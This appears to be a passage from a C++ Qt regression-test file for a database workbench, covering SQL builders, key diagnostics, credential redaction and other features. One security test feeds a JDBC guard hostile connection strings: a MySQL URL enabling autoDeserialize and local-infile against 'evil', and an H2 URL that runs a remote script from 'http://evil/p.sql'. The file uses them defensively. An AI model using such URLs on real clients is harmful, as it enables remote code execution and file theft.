void WorkbenchRegressionTest::testSprintYBugFixesAndRegressions() {
    // Y2 regression (dbeaver#9964): buildSafeRowDeleteSql formats PostgreSQL UUID PK cleanly
    {
        quesail::TableDefinition schema;
        schema.node.kind = QStringLiteral("table");
        schema.node.schema = QStringLiteral("public");
        schema.node.object = QStringLiteral("sessions");
        quesail::TableColumn pkCol;
        pkCol.name = QStringLiteral("session_id");
        pkCol.type = QStringLiteral("uuid");
        pkCol.primaryKey = 1;
        schema.columns << pkCol;

        quesail::DataRowChange change;
        change.state = quesail::DataRowState::Deleted;
        change.original = {QStringLiteral("550E8400-E29B-41D4-A716-446655440000")};

        const QString delSql = quesail::buildSafeRowDeleteSql(quesail::DatabaseKind::PostgreSQL, schema, change, false);
        QVERIFY(delSql.contains(QStringLiteral("\"session_id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid")));
    }

    // Y3 security regression: Reject credentials in quesail:// deep links & foreign schemes
    {
        QString err;
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("quesail://alice:secret@open?connection=prod"), &err).has_value());
        QVERIFY(!err.isEmpty());
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("quesail://open?connection=prod&password=123"), &err).has_value());
        QVERIFY(!quesail::parseQuesailDeepLink(QStringLiteral("https://example.com/open?connection=prod"), &err).has_value());
    }

    // Y5 diagnostics regression (pgadmin4#9090): PPK, passphrase-locked PEM, missing & garbage key files
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(dir.filePath(QStringLiteral("missing_key"))).code,
                 quesail::SshKeyDiagnosticCode::NotFound);

        const QString ppkPath = dir.filePath(QStringLiteral("putty.ppk"));
        {
            QFile f(ppkPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("PuTTY-User-Key-File-2: ssh-rsa\n");
        }
        const auto ppkDiag = quesail::diagnoseSshPrivateKeyFile(ppkPath);
        QCOMPARE(ppkDiag.code, quesail::SshKeyDiagnosticCode::PuttyPpkUnsupported);
        QVERIFY(!ppkDiag.usable);

        const QString encPath = dir.filePath(QStringLiteral("enc.pem"));
        {
            QFile f(encPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-----BEGIN ENCRYPTED PRIVATE KEY-----\nMII...\n-----END ENCRYPTED PRIVATE KEY-----\n");
            f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        }
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(encPath, false).code,
                 quesail::SshKeyDiagnosticCode::PassphraseRequired);
        QCOMPARE(quesail::diagnoseSshPrivateKeyFile(encPath, true).code,
                 quesail::SshKeyDiagnosticCode::Ok);
    }

    // Y10 security regression: Exported history SQL & JSON redact credential literals
    {
        quesail::QueryHistoryEntry sensitive;
        sensitive.executedAtUtcMs = 1700000000000LL;
        sensitive.sql = QStringLiteral("ALTER USER bob IDENTIFIED BY 'SuperSecret99!'");
        const QString sql = quesail::exportQueryHistorySql({sensitive});
        const QByteArray json = quesail::exportQueryHistoryJson({sensitive});
        QVERIFY(!sql.contains(QStringLiteral("SuperSecret99!")));
        QVERIFY(!json.contains("SuperSecret99!"));
    }
}

void WorkbenchRegressionTest::testSprintZFeatures() {
    // Z1 (dbeaver#18965 + dbeaver#36487): IANA canonical timezone normalization
    {
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Asia/Calcutta")), QStringLiteral("Asia/Kolkata"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("europe/kiev")), QStringLiteral("Europe/Kyiv"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Etc/UTC")), QStringLiteral("UTC"));
        QCOMPARE(quesail::normalizeIanaTimeZone(QStringLiteral("Asia/Shanghai")), QStringLiteral("Asia/Shanghai"));
    }

    // Z2 (TablePlus#1118): Check Constraints summary & ALTER ADD CHECK SQL extractor
    {
        quesail::ConnectionProfile profile;
        profile.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("orders");
        quesail::TableObject chkNamed;
        chkNamed.kind = quesail::TableObjectKind::Check;
        chkNamed.name = QStringLiteral("chk_positive_total");
        chkNamed.expression = QStringLiteral("total >= 0");
        chkNamed.enabled = false;
        quesail::TableObject chkAnon;
        chkAnon.kind = quesail::TableObjectKind::Check;
        chkAnon.expression = QStringLiteral("qty > 0");
        tbl.objects << chkNamed << chkAnon;

        const auto checks = quesail::extractCheckConstraintSummaries(profile, tbl);
        QCOMPARE(checks.size(), 2);
        QVERIFY(checks.at(0).alterAddSql.contains(QStringLiteral("ADD CONSTRAINT `chk_positive_total` CHECK (total >= 0) NOT ENFORCED")));
        QVERIFY(checks.at(1).alterAddSql.contains(QStringLiteral("ADD CHECK (qty > 0)")));
    }

    // Z3 (dbeaver#11140): Default composite PK ORDER BY policy
    {
        quesail::TableDefinition schema;
        quesail::TableColumn colTenant;
        colTenant.name = QStringLiteral("tenant_id");
        colTenant.primaryKey = 2;
        quesail::TableColumn colId;
        colId.name = QStringLiteral("id");
        colId.primaryKey = 1;
        quesail::TableColumn colName;
        colName.name = QStringLiteral("name");
        schema.columns << colTenant << colId << colName;

        const auto ascOrder = quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::Ascending);
        QCOMPARE(ascOrder.size(), 2);
        QCOMPARE(ascOrder.at(0).column, QStringLiteral("id"));
        QVERIFY(!ascOrder.at(0).descending);
        QCOMPARE(ascOrder.at(1).column, QStringLiteral("tenant_id"));
        QVERIFY(!ascOrder.at(1).descending);

        const auto descOrder = quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::Descending);
        QCOMPARE(descOrder.size(), 2);
        QVERIFY(descOrder.at(0).descending);
        QVERIFY(quesail::defaultPrimaryKeyOrder(schema, quesail::TablePkSortPolicy::None).isEmpty());
    }

    // Z4 (TablePlus#338 + Sequel-Ace#1693): Auto-refresh presets & safe clamp
    {
        const auto presets = quesail::autoRefreshIntervalPresets();
        QVERIFY(presets.size() >= 5);
        QCOMPARE(presets.first().intervalMs, 0);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(0), 0);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(100), 1000);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(5000), 5000);
        QCOMPARE(quesail::clampAutoRefreshIntervalMs(99999999), 3600000);
    }

    // Z5 (dbeaver#4738): Headless SQL file preflight summary
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString roPath = dir.filePath(QStringLiteral("report.sql"));
        {
            QFile f(roPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;\nSHOW TABLES;\nSELECT * FROM orders;\n");
        }
        const auto roSummary = quesail::inspectSqlFilePreflight(roPath, quesail::DatabaseKind::MySQL, 2);
        QVERIFY2(roSummary.error.isEmpty(), qPrintable(roSummary.error));
        QCOMPARE(roSummary.statementCount, 3);
        QVERIFY(!roSummary.hasWriteOrDdl);
        QVERIFY(!roSummary.hasClientDirectives);
        QCOMPARE(roSummary.previewStatements.size(), 2);

        const QString ddlPath = dir.filePath(QStringLiteral("migrate.sql"));
        {
            QFile f(ddlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;\nDROP TABLE old_logs;\n");
        }
        const auto ddlSummary = quesail::inspectSqlFilePreflight(ddlPath, quesail::DatabaseKind::MySQL);
        QCOMPARE(ddlSummary.statementCount, 2);
        QVERIFY(ddlSummary.hasWriteOrDdl);
    }

    // Z6 (ardm#1165): Redis Cluster INFO keyspace aggregator
    {
        const QString node1 = QStringLiteral("# Keyspace\ndb0:keys=100,expires=10,avg_ttl=500\ndb1:keys=20,expires=0\n");
        const QString node2 = QStringLiteral("# Keyspace\ndb0:keys=250,expires=25,avg_ttl=700\n");
        const auto cluster = quesail::aggregateRedisClusterKeyCounts({node1, node2});
        QCOMPARE(cluster.nodeCount, 2);
        QCOMPARE(cluster.totalKeys, qint64(370));
        QCOMPARE(cluster.totalExpires, qint64(35));
        QCOMPARE(cluster.databases.size(), 2);
        QCOMPARE(cluster.databases.at(0).keys, qint64(350));
    }

    // Z7 (TablePlus#193): Team Sync diff summary Markdown report
    {
        QVector<quesail::TeamDiffItem> diffs;
        diffs.push_back({QStringLiteral("connection"), QStringLiteral("c1"), QStringLiteral("Prod PG"),
                         quesail::TeamDiffKind::Modified, QStringLiteral("host=old"), QStringLiteral("host=new")});
        diffs.push_back({QStringLiteral("snippet"), QStringLiteral("s1"), QStringLiteral("Top Queries"),
                         quesail::TeamDiffKind::OnlyRemote, {}, QStringLiteral("SELECT *")});
        const QString md = quesail::formatTeamDiffSummaryMarkdown(diffs);
        QVERIFY(md.contains(QStringLiteral("仅远端 1 项")));
        QVERIFY(md.contains(QStringLiteral("冲突变更 1 项")));
        QVERIFY(md.contains(QStringLiteral("Prod PG")));
        QVERIFY(md.contains(QStringLiteral("Top Queries")));
    }

    // Z8 (dbeaver#6064 + Sequel-Ace#1227): Multi-line batch transforms
    {
        const QString raw = QStringLiteral("alice\nbob\nalice\n  \ncharlie's");
        const QString quoted = SqlEditor::transformSelectedLines(
            QStringLiteral("a\nO'Brien\n\n"), SqlEditor::LineTransformMode::QuoteSingle);
        QCOMPARE(quoted, QStringLiteral("'a'\n'O''Brien'\n\n"));

        const QString noEmpty = SqlEditor::transformSelectedLines(raw, SqlEditor::LineTransformMode::RemoveEmptyLines);
        const QString dedup = SqlEditor::transformSelectedLines(noEmpty, SqlEditor::LineTransformMode::DeduplicateLines);
        QCOMPARE(dedup, QStringLiteral("alice\nbob\ncharlie's"));

        const QString sorted = SqlEditor::transformSelectedLines(
            QStringLiteral("zeta\nAlpha\nbeta"), SqlEditor::LineTransformMode::SortAscending);
        QCOMPARE(sorted, QStringLiteral("Alpha\nbeta\nzeta"));
    }
}

void WorkbenchRegressionTest::testSprintZBugFixesAndRegressions() {
    // Z5 regression: Client directives detection & missing file handling
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString psqlPath = dir.filePath(QStringLiteral("client.sql"));
        {
            QFile f(psqlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("\\i schema.sql\nSELECT 1;\n");
        }
        const auto s = quesail::inspectSqlFilePreflight(psqlPath, quesail::DatabaseKind::PostgreSQL);
        QVERIFY(s.hasClientDirectives);
        QVERIFY(s.hasWriteOrDdl);

        const auto missing = quesail::inspectSqlFilePreflight(dir.filePath(QStringLiteral("missing.sql")),
                                                               quesail::DatabaseKind::SQLite);
        QVERIFY(!missing.error.isEmpty());
    }

    // Z9 regression (Sequel-Ace#1806 + dbeaver#7693): Session context drift detection
    {
        const auto pgDrift = quesail::detectSessionContextDrift(
            {QStringLiteral("app"), QStringLiteral("public")},
            {QStringLiteral("app"), QStringLiteral("audit")},
            quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgDrift.hasDrift());
        QVERIFY(!pgDrift.databaseChanged);
        QVERIFY(pgDrift.schemaChanged);
        QVERIFY(pgDrift.summary.contains(QStringLiteral("audit")));

        const auto mysqlCaseSame = quesail::detectSessionContextDrift(
            {QStringLiteral("ShopDB"), {}},
            {QStringLiteral("shopdb"), {}},
            quesail::DatabaseKind::MySQL);
        QVERIFY(!mysqlCaseSame.hasDrift());

        const auto pgCaseDiff = quesail::detectSessionContextDrift(
            {QStringLiteral("ShopDB"), {}},
            {QStringLiteral("shopdb"), {}},
            quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgCaseDiff.hasDrift());
    }

    // Z10 security regression (Chat2DB#370 + ardm#294): JDBC gadget URL guard & TLS SNI validation
    {
        QStringList findings;
        QVERIFY(!quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:mysql://evil:3306/db?autoDeserialize=true&allowLoadLocalInfile=true"), &findings));
        QCOMPARE(findings.size(), 2);

        QVERIFY(!quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:h2:mem:test;INIT%3DRUNSCRIPT%20FROM%20'http://evil/p.sql'"), &findings));
        QVERIFY(findings.contains(QStringLiteral("INIT=RUNSCRIPT")));

        QVERIFY(quesail::inspectJdbcUrlSecurity(
            QStringLiteral("jdbc:postgresql://db.internal:5432/app?sslmode=verify-full"), &findings));
        QVERIFY(findings.isEmpty());

        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("127.0.0.1")), QString());
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("[::1]")), QString());
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("redis.internal")), QStringLiteral("redis.internal"));
        QCOMPARE(quesail::effectiveTlsSniHost(QStringLiteral("10.0.0.8"), QStringLiteral("tls.redis.example")),
                 QStringLiteral("tls.redis.example"));
    }
}

void WorkbenchRegressionTest::testSprintAAFeatures() {
    // AA1 (primary-mirror#17001): Oracle comment DDL & CHAR/BYTE character type formatter
    {
        quesail::ConnectionProfile oraProfile;
        oraProfile.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode node;
        node.schema = QStringLiteral("APP");
        node.object = QStringLiteral("ORDERS");
        QCOMPARE(quesail::oracleCommentDdl(oraProfile, node, QStringLiteral("remark"), QStringLiteral("O'Brien note")),
                 QStringLiteral("COMMENT ON COLUMN \"APP\".\"ORDERS\".\"remark\" IS 'O''Brien note'"));
        QCOMPARE(quesail::formatOracleCharacterType(QStringLiteral("VARCHAR2"), 64, QStringLiteral("C")),
                 QStringLiteral("VARCHAR2(64 CHAR)"));
        QCOMPARE(quesail::formatOracleCharacterType(QStringLiteral("VARCHAR2"), 32, QStringLiteral("B")),
                 QStringLiteral("VARCHAR2(32 BYTE)"));
    }

    // AA2 (primary-mirror#16978): Deduplicated ORDER BY sort-term normalizer
    {
        const QVector<quesail::DataSortTerm> raw{
            {QStringLiteral("id"), false},
            {QStringLiteral("created_at"), false},
            {QStringLiteral("ID"), true}
        };
        const auto norm = quesail::normalizeDataSortTerms(raw);
        QCOMPARE(norm.size(), 2);
        QCOMPARE(norm.at(0).column, QStringLiteral("id"));
        QVERIFY(norm.at(0).descending);
        QCOMPARE(norm.at(1).column, QStringLiteral("created_at"));
    }

    // AA3 (primary-mirror#16928): Rqlite HTTP/HTTPS endpoint URL normalizer
    {
        quesail::ConnectionProfile p;
        p.driver = quesail::DatabaseKind::Rqlite;
        p.host = QStringLiteral("rqlite.corp");
        p.port = 4443;
        p.tls = true;
        QCOMPARE(quesail::buildRqliteEndpointUrl(p, QByteArrayLiteral("/db/query")),
                 QStringLiteral("https://rqlite.corp:4443/db/query"));

        quesail::ConnectionProfile bare;
        bare.driver = quesail::DatabaseKind::Rqlite;
        bare.host = QStringLiteral("127.0.0.1");
        QCOMPARE(quesail::buildRqliteEndpointUrl(bare, QByteArrayLiteral("db/execute")),
                 QStringLiteral("http://127.0.0.1:4001/db/execute"));
    }

    // AA4 (primary-mirror#16840): SQLite LocalStore WAL checkpoint & size health check
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("workspace.sqlite"));
        quesail::LocalStore store(dbPath);
        store.putDocument(QStringLiteral("k1"), QByteArrayLiteral("{\"ok\":true}"));
        qint64 walAfter = -1;
        QVERIFY(store.checkpointWal(&walAfter));
        QCOMPARE(walAfter, qint64(0));
        const auto health = quesail::checkSqliteWalHealth(dbPath, 1024);
        QVERIFY(health.dbBytes > 0);
        QVERIFY(!health.exceedsThreshold);
    }

    // AA5 (primary-mirror#16645): Cross-version Schema Compare DDL compatibility adapter
    {
        const QString mysql8Ddl = QStringLiteral(
            "CREATE TABLE t (id BIGINT, secret INT INVISIBLE, CONSTRAINT chk CHECK (id > 0) NOT ENFORCED) COLLATE=utf8mb4_0900_ai_ci;");
        QStringList notes;
        const QString downgraded = quesail::adaptDdlForTargetVersion(
            mysql8Ddl, quesail::DatabaseKind::MySQL, quesail::DatabaseVersion::MySQL5_7, &notes);
        QVERIFY(downgraded.contains(QStringLiteral("utf8mb4_general_ci")));
        QVERIFY(!downgraded.contains(QStringLiteral("INVISIBLE")));
        QVERIFY(!downgraded.contains(QStringLiteral("NOT ENFORCED")));
        QCOMPARE(notes.size(), 3);
    }

    // AA6 (primary-mirror#16795): Streaming qint64 SQL file statement/line scanner
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString path = dir.filePath(QStringLiteral("dump.sql"));
        {
            QFile f(path);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("-- comment ; ignored\nINSERT INTO t VALUES ('a;b');\n/* block ; comment */\nSELECT 1;\n");
        }
        const auto stats = quesail::scanSqlFileStats(path);
        QVERIFY2(stats.error.isEmpty(), qPrintable(stats.error));
        QCOMPARE(stats.lineCount, qint64(4));
        QCOMPARE(stats.statementCount, qint64(2));
        QVERIFY(stats.totalBytes > 40);
    }

    // AA7 (dbeaver#18393): DuckDB Parquet export SQL builder
    {
        const QString copySql = quesail::buildDuckDbCopyToParquetSql(
            QStringLiteral("SELECT * FROM events;"),
            QStringLiteral("/tmp/out's.parquet"),
            quesail::ParquetCompression::Zstd);
        QCOMPARE(copySql, QStringLiteral("COPY (SELECT * FROM events) TO '/tmp/out''s.parquet' (FORMAT PARQUET, COMPRESSION ZSTD)"));
    }

    // AA8 (TablePlus#2921): GCP ADC non-secret credentials discovery
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString adcPath = dir.filePath(QStringLiteral("application_default_credentials.json"));
        {
            QFile f(adcPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write(QByteArrayLiteral(
                "{\"type\":\"authorized_user\",\"quota_project_id\":\"analytics-prod\","
                "\"client_secret\":\"must-not-expose\",\"refresh_token\":\"1//secret\"}"));
        }
        const auto adc = quesail::discoverGcpAdcCredentials(adcPath);
        QVERIFY2(adc.found, qPrintable(adc.error));
        QCOMPARE(adc.credentialType, QStringLiteral("authorized_user"));
        QCOMPARE(adc.projectId, QStringLiteral("analytics-prod"));
    }

    // AA9 (TablePlus#607): Table column reordering & MySQL MODIFY COLUMN AFTER / FIRST
    {
        quesail::ConnectionProfile mysqlProfile;
        mysqlProfile.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("users");
        quesail::TableColumn c1, c2, c3;
        c1.name = QStringLiteral("id"); c1.type = QStringLiteral("BIGINT"); c1.nullable = false;
        c2.name = QStringLiteral("email"); c2.type = QStringLiteral("VARCHAR(128)"); c2.nullable = true;
        c3.name = QStringLiteral("name"); c3.type = QStringLiteral("VARCHAR(64)"); c3.nullable = false;
        tbl.columns << c1 << c2 << c3;

        const auto moveFirst = quesail::buildColumnReorderSql(mysqlProfile, tbl, 2, 0);
        QVERIFY(moveFirst.supportedInPlace);
        QVERIFY(moveFirst.sql.contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(64) NOT NULL FIRST")));

        const auto moveAfter = quesail::buildColumnReorderSql(mysqlProfile, tbl, 2, 1);
        QVERIFY(moveAfter.supportedInPlace);
        QVERIFY(moveAfter.sql.contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(64) NOT NULL AFTER `id`")));

        QVERIFY(quesail::reorderTableColumns(tbl, 2, 1));
        QCOMPARE(tbl.columns.at(1).name, QStringLiteral("name"));
    }

    // AA10 (primary-mirror#17006): OpenGauss/PostgreSQL sequence create & setval sync DDL
    {
        quesail::SequenceSyncSpec spec;
        spec.schema = QStringLiteral("public");
        spec.name = QStringLiteral("orders_id_seq");
        spec.incrementBy = 1;
        spec.startValue = 1;
        spec.cacheSize = 20;
        spec.lastValue = 4200;
        spec.isCalled = true;

        const QStringList stmts = quesail::buildSequenceCreateOrSyncSql(quesail::DatabaseKind::OpenGauss, spec);
        QCOMPARE(stmts.size(), 2);
        QVERIFY(stmts.at(0).contains(QStringLiteral("CREATE SEQUENCE IF NOT EXISTS \"public\".\"orders_id_seq\"")));
        QVERIFY(stmts.at(1).contains(QStringLiteral("SELECT setval('\"public\".\"orders_id_seq\"', 4200, true);")));
    }
}

void WorkbenchRegressionTest::testSprintAABugFixesAndRegressions() {
    // AA1 regression (primary-mirror#17001): Clearing Oracle comment uses IS '', never IS NULL (ORA-01780)
    {
        quesail::ConnectionProfile ora;
        ora.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode node;
        node.object = QStringLiteral("EMP");
        const QString clearCol = quesail::oracleCommentDdl(ora, node, QStringLiteral("NOTE"), QString());
        QVERIFY(clearCol.endsWith(QStringLiteral("IS ''")));
        QVERIFY(!clearCol.contains(QStringLiteral("IS NULL")));
    }

    // AA5 regression (primary-mirror#16645): PG12 strips CREATE OR REPLACE TRIGGER & MySQL 8 stays unchanged
    {
        const QString pgTrig = QStringLiteral("CREATE OR REPLACE TRIGGER trg_u AFTER UPDATE ON t FOR EACH ROW EXECUTE FUNCTION f();");
        const QString adapted = quesail::adaptDdlForTargetVersion(
            pgTrig, quesail::DatabaseKind::PostgreSQL, quesail::DatabaseVersion::PostgreSQL12);
        QVERIFY(adapted.startsWith(QStringLiteral("CREATE TRIGGER trg_u")));
        QCOMPARE(quesail::adaptDdlForTargetVersion(pgTrig, quesail::DatabaseKind::PostgreSQL, quesail::DatabaseVersion::PostgreSQL16),
                 pgTrig);
    }

    // AA6 & AA9 & AA10 regressions: Cancelled SQL scan, non-MySQL rebuild notice, invalid seq spec
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString p = dir.filePath(QStringLiteral("cancel.sql"));
        {
            QFile f(p);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("SELECT 1;");
        }
        auto cancel = quesail::cancellation();
        cancel->store(true);
        const auto cancelled = quesail::scanSqlFileStats(p, cancel);
        QVERIFY(cancelled.cancelled);

        quesail::ConnectionProfile pgProfile;
        pgProfile.driver = quesail::DatabaseKind::PostgreSQL;
        quesail::TableDefinition tbl;
        tbl.node.object = QStringLiteral("users");
        tbl.columns << quesail::TableColumn{{}, QStringLiteral("a"), QStringLiteral("int")}
                    << quesail::TableColumn{{}, QStringLiteral("b"), QStringLiteral("int")};
        const auto plan = quesail::buildColumnReorderSql(pgProfile, tbl, 1, 0);
        QVERIFY(!plan.supportedInPlace);
        QVERIFY(plan.requiresTableRebuild);

        quesail::SequenceSyncSpec invalidSeq;
        invalidSeq.name = QStringLiteral("bad_seq");
        invalidSeq.incrementBy = 0;
        QVERIFY(quesail::buildSequenceCreateOrSyncSql(quesail::DatabaseKind::OpenGauss, invalidSeq).isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintABFeatures() {
    // AB1 (primary-mirror#16982 + #16702): Oracle DDL display toggles & Oracle 11g view source fallback SQL
    {
        const QString rawDdl = QStringLiteral(
            "CREATE TABLE \"APP\".\"ORDERS\" (\n"
            "  \"ID\" NUMBER NOT NULL\n"
            ") SEGMENT CREATION IMMEDIATE PCTFREE 10 LOGGING STORAGE(INITIAL 65536 NEXT 1048576) TABLESPACE \"USERS\";");
        quesail::OracleDdlDisplayOptions opts;
        opts.includeStorage = false;
        opts.includeTablespace = false;
        opts.includeSegmentAttributes = false;
        opts.includeSchemaPrefix = false;
        const QString compact = quesail::formatOracleDdlForDisplay(rawDdl, opts);
        QVERIFY(compact.contains(QStringLiteral("CREATE TABLE \"ORDERS\"")));
        QVERIFY(!compact.contains(QStringLiteral("STORAGE(")));
        QVERIFY(!compact.contains(QStringLiteral("TABLESPACE")));
        QVERIFY(!compact.contains(QStringLiteral("PCTFREE")));

        QCOMPARE(quesail::oracleViewSourceFallbackSql(QStringLiteral("hr"), QStringLiteral("emp_v")),
                 QStringLiteral("SELECT TEXT FROM ALL_VIEWS WHERE OWNER = 'HR' AND VIEW_NAME = 'EMP_V'"));
    }

    // AB2 (primary-mirror#16695 + #16847): OceanBase Oracle source SQL & safe CLOB projection
    {
        QCOMPARE(quesail::oceanBaseOracleSourceSql(QStringLiteral("sys"), QStringLiteral("proc_a"), QStringLiteral("PACKAGE BODY")),
                 QStringLiteral("SELECT TEXT FROM ALL_SOURCE WHERE OWNER = 'SYS' AND NAME = 'PROC_A' AND TYPE = 'PACKAGE BODY' ORDER BY LINE"));
        QCOMPARE(quesail::oceanBaseSafeClobSelectExpr(QStringLiteral("payload"), quesail::DatabaseKind::OceanBaseOracle, 4000),
                 QStringLiteral("DBMS_LOB.SUBSTR(\"payload\", 4000, 1) AS \"payload\""));
        QCOMPARE(quesail::oceanBaseSafeClobSelectExpr(QStringLiteral("payload"), quesail::DatabaseKind::OceanBase, 2000),
                 QStringLiteral("LEFT(`payload`, 2000) AS `payload`"));
    }

    // AB3 (primary-mirror#16823): OpenGauss PG-dump sanitizer
    {
        const QString pgDump = QStringLiteral(
            "SET default_table_access_method = heap;\n"
            "SET idle_in_transaction_session_timeout = 0;\n"
            "CREATE TABLE items (id BIGINT GENERATED ALWAYS AS IDENTITY PRIMARY KEY, name TEXT);");
        QStringList notes;
        const QString adapted = quesail::sanitizePgDumpForOpenGauss(pgDump, &notes);
        QVERIFY(adapted.contains(QStringLiteral("-- [openGauss-compat] SET default_table_access_method")));
        QVERIFY(adapted.contains(QStringLiteral("-- [openGauss-compat] SET idle_in_transaction_session_timeout")));
        QVERIFY(adapted.contains(QStringLiteral("BIGSERIAL PRIMARY KEY")));
        QCOMPARE(notes.size(), 2);
    }

    // AB4 (primary-mirror#16689): MongoDB collection validation & listCollections command
    {
        QVERIFY(quesail::isValidMongoCollectionName(QStringLiteral("orders_2026")));
        QVERIFY(!quesail::isValidMongoCollectionName(QStringLiteral("system.users")));
        QVERIFY(!quesail::isValidMongoCollectionName(QStringLiteral("bad$name")));
        const QJsonObject cmd = quesail::mongoListCollectionsCommand(true, true);
        QCOMPARE(cmd.value(QStringLiteral("listCollections")).toInt(), 1);
        QVERIFY(cmd.value(QStringLiteral("nameOnly")).toBool());
        QVERIFY(cmd.value(QStringLiteral("filter")).isObject());
    }

    // AB5 (HeidiSQL#156): Composite multi-column FK jump WHERE builder
    {
        const QString whereSql = quesail::buildCompositeFkJumpFilterSql(
            {QStringLiteral("tenant_id"), QStringLiteral("user_id")},
            {QVariant(7), QVariant(QStringLiteral("u_99"))},
            quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(whereSql, QStringLiteral("\"tenant_id\" = 7 AND \"user_id\" = 'u_99'"));
    }

    // AB6 (primary-mirror#16673): File Associations settings persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString path = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings saved;
        saved.fileAssociations.associateSql = true;
        saved.fileAssociations.associateParquet = true;
        saved.fileAssociations.associateCsv = true;
        saved.fileAssociations.associateDuckDb = false;
        saveApplicationSettings(path, saved);

        const ApplicationSettings loaded = loadApplicationSettings(path);
        QVERIFY(loaded.fileAssociations.associateSql);
        QVERIFY(loaded.fileAssociations.associateParquet);
        QVERIFY(loaded.fileAssociations.associateCsv);
        QVERIFY(!loaded.fileAssociations.associateDuckDb);
    }

    // AB7 (primary-mirror#16678): Remote backup object key & retention pruner
    {
        const QDateTime dt(QDate(2026, 12, 14), QTime(7, 30, 0), Qt::UTC);
        const QString key = quesail::buildRemoteBackupObjectKey(
            QStringLiteral("prod-backups"), QStringLiteral("Main PG"), QStringLiteral("orders_db"),
            QStringLiteral("sql.gz"), dt);
        QCOMPARE(key, QStringLiteral("prod-backups/Main_PG/orders_db_20261214T073000Z.sql.gz"));

        const qint64 dayMs = 86400000LL;
        const qint64 now = 100 * dayMs;
        const QVector<QPair<QString, qint64>> existing{
            {QStringLiteral("k_newest"), now - 1 * dayMs},
            {QStringLiteral("k_mid"), now - 5 * dayMs},
            {QStringLiteral("k_overcount"), now - 10 * dayMs},
            {QStringLiteral("k_expired"), now - 45 * dayMs}
        };
        const QStringList expired = quesail::selectExpiredBackupKeys(existing, {2, 30}, now);
        QCOMPARE(expired, (QStringList{QStringLiteral("k_expired"), QStringLiteral("k_overcount")}));
    }

    // AB8 (primary-mirror#16786): MariaDB/MySQL dump diagnostics & flag sanitizer
    {
        const QString diag = quesail::diagnoseDatabaseDumpError(
            quesail::DatabaseKind::MariaDB,
            QStringLiteral("mysqldump: Couldn't execute 'SHOW CREATE TABLE': KEY_PROVIDER_UNAVAILABLE"));
        QVERIFY(diag.contains(QStringLiteral("KEY_PROVIDER_UNAVAILABLE")));

        const QStringList rawArgs{QStringLiteral("--single-transaction"), QStringLiteral("--column-statistics=0"),
                                  QStringLiteral("--set-gtid-purged=OFF"), QStringLiteral("--databases")};
        const QStringList mariaArgs = quesail::sanitizeMysqlDumpArguments(quesail::DatabaseKind::MariaDB, rawArgs);
        QCOMPARE(mariaArgs, (QStringList{QStringLiteral("--single-transaction"), QStringLiteral("--databases")}));
        QCOMPARE(quesail::sanitizeMysqlDumpArguments(quesail::DatabaseKind::MySQL, rawArgs), rawArgs);
    }

    // AB9 (primary-mirror#16763): Multi-result-set summary
    {
        quesail::QueryResult f1, f2, f3;
        f1.columns = {QStringLiteral("id")}; f1.rows = {{1}, {2}};
        f2.affectedRows = 5;
        f3.columns = {QStringLiteral("name")}; f3.rows = {{QStringLiteral("alice")}};
        const auto sum = quesail::summarizeMultiResultBatch({f1, f2, f3});
        QCOMPARE(sum.totalFrames, 3);
        QCOMPARE(sum.tabularFrames, 2);
        QCOMPARE(sum.totalReturnedRows, qint64(3));
        QCOMPARE(sum.totalAffectedRows, qint64(5));
        QCOMPARE(sum.tabularIndices, (QVector<int>{0, 2}));
    }

    // AB10 (primary-mirror#16741): Tree scroll anchor capture & restore
    {
        QTreeWidget tree;
        for (int i = 0; i < 40; ++i) {
            auto* item = new QTreeWidgetItem(&tree);
